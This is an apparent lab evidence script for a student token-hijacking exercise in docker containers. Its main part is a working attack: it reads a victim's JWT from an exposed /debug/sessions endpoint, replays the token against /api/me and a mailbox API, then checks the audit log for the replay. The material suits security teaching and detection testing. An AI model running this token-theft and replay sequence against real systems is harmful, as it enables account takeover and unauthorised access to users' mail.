#!/bin/bash
source /tmp/ev_header.sh
clear
H 'DATN LAB — B4 TOKEN HIJACKING'
echo 'Run: EVID-20261202 | attacker 172.26.0.3'
echo
C 'curl /debug/sessions; extract JWT; call /api/me'
docker exec -i web-attk-identity-session-hijacking.attacker.student bash -s <<'INNER'
BASE=http://172.26.0.2:8000
curl -s "$BASE/debug/sessions" -o /tmp/live_sessions.json
JWT=$(jq -r '.sessions[] | select(.type=="jwt" and .user_id=="user01@datn.local") | .token' /tmp/live_sessions.json | head -1)
JTI=$(jq -r '.sessions[] | select(.type=="jwt" and .user_id=="user01@datn.local") | .jti' /tmp/live_sessions.json | head -1)
SESS=$(jq -r '.sessions[] | select(.type=="web" and .user_id=="user01@datn.local" and .src_ip=="172.26.0.3") | .jti' /tmp/live_sessions.json | head -1)
echo "stolen token jti: $JTI"
echo "attacker session jti: $SESS"
echo "$JWT" > /tmp/live_victim.jwt
curl -s -o /dev/null -w 'api/me: HTTP %{http_code}\n' -H "Authorization: Bearer $JWT" "$BASE/api/me"
curl -s -o /dev/null -w 'api/mailbox: HTTP %{http_code}\n' -H "Authorization: Bearer $JWT" "$BASE/api/mailbox/summary"
INNER
echo
S '[AUDIT LOG]'
C 'jq select api_access replay'
docker exec web-attk-identity-session-hijacking.victim-portal.student jq -r 'select(.event_type=="api_access" and .replay==true) | "api_access src=\(.src_ip) token_src=\(.token_src) replay=\(.replay) jti=\(.jti)"' /var/log/datn/app.jsonl | tail -1
echo
echo 'Expected: API 200 with token issued from .4'
